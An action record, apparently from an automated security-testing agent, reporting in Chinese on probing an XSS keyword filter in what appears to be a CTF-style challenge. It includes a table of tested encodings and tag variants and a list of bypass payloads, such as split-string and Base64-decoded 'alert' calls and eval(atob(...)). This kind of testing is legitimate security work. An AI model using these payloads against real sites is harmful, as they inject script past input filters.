# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 关键字与编码过滤探测结果 (1-3-2)\n\n### 核心发现：`alert` 是唯一被字符串级拦截的关键字\n\n| 测试值 | 响应行为 | 判定 |\n|--------|----------|------|\n| `alert` | \"Sorry you can't use: 'alert'\"，输入未反射，body 811B | **删除(整条拒绝)** |\n| `script` / `SCRIPT` / `ScRiPt` | 原样反射+TypeError | 未过滤 |\n| `javascript:` | 原样反射+TypeError | 未过滤 |\n| `document.cookie` | 原样反射+TypeError | 未过滤 |\n| `eval(` | 原样反射+TypeError | 未过滤 |\n| `top.location` / `self.location` | 原样反射+TypeError | 未过滤 |\n| `fetch(` / `XMLHttpRequest` | 原样反射+TypeError | 未过滤 |\n| `import` / `constructor` / `String.fromCharCode` | 原样反射+TypeError | 未过滤 |\n| `%3Cscript%3E` | 解码后反射为 `\u003cscript\u003e` | 未过滤 |\n| `\u0026#60;script\u0026#62;` | 反射为字面量 `\u0026#60;script\u0026#62;` (未HTML解码) | 未过滤 |\n| `%3Cscr%00ipt%3E` | 反射为 `\u003cscr\\x00ipt\u003e` (null byte保留) | 未过滤 |\n| `\u003csc\u003c!-- --\u003eript\u003e` | 原样反射 | 未过滤 |\n| `%3Cscript%09%3E` | 反射为 `\u003cscript\\t\u003e` | 未过滤 |\n| `%22` / `%27` | 反射为 `\"` / `'` | 未过滤 |\n| `` `XSS` `` | 反射为 `` `XSS` `` | 未过滤 |\n\n### 过滤规则完整模型\n\n1. **字符串级过滤**：仅检查输入中是否包含子串 `alert`（大小写敏感性待进一步确认）。命中时直接返回拒绝消息，输入不反射。\n2. **标签/属性级过滤**：无。所有HTML标签名和事件属性名均畅通。\n3. **编码/特殊字符过滤**：无。单引号、双引号、反引号、null byte、tab、HTML实体均畅通。\n4. **JS沙箱限制**：`alert` 函数在沙箱中被定义为 unconfigurable property，调用时触发 TypeError。服务端捕获该 TypeError 并报告 \"attempting to change the setter of an unconfigurable property\"。\n\n### 绕过方向结论\n\npayload 中**不能包含字面量 `alert`**（字符串级过滤），需通过 JavaScript 表达式构造 alert 函数引用：\n- `top['al'+'ert']('XSS')` — 拆分字符串避免连续 `alert` 子串\n- `self['al'+'ert']('XSS')`\n- `this['al'+'ert']('XSS')`\n- `constructor['al'+'ert']('XSS')`\n- `atob('YWxlcnQ=')('XSS')` — Base64 解码后调用\n- `eval(atob('YWxlcnQoJ1hTUycp'))` — eval 间接执行\n\n同时需绕过沙箱中 alert 的 TypeError（非 configurable），通过 `top`/`self` 等全局对象引用可能绕过当前 scope 的锁定定义。","identifier":"evidence_keyword_filter_result","next_movements":[{"id":"keyword_and_encoding_filter_probe","op":"done"}]}
```

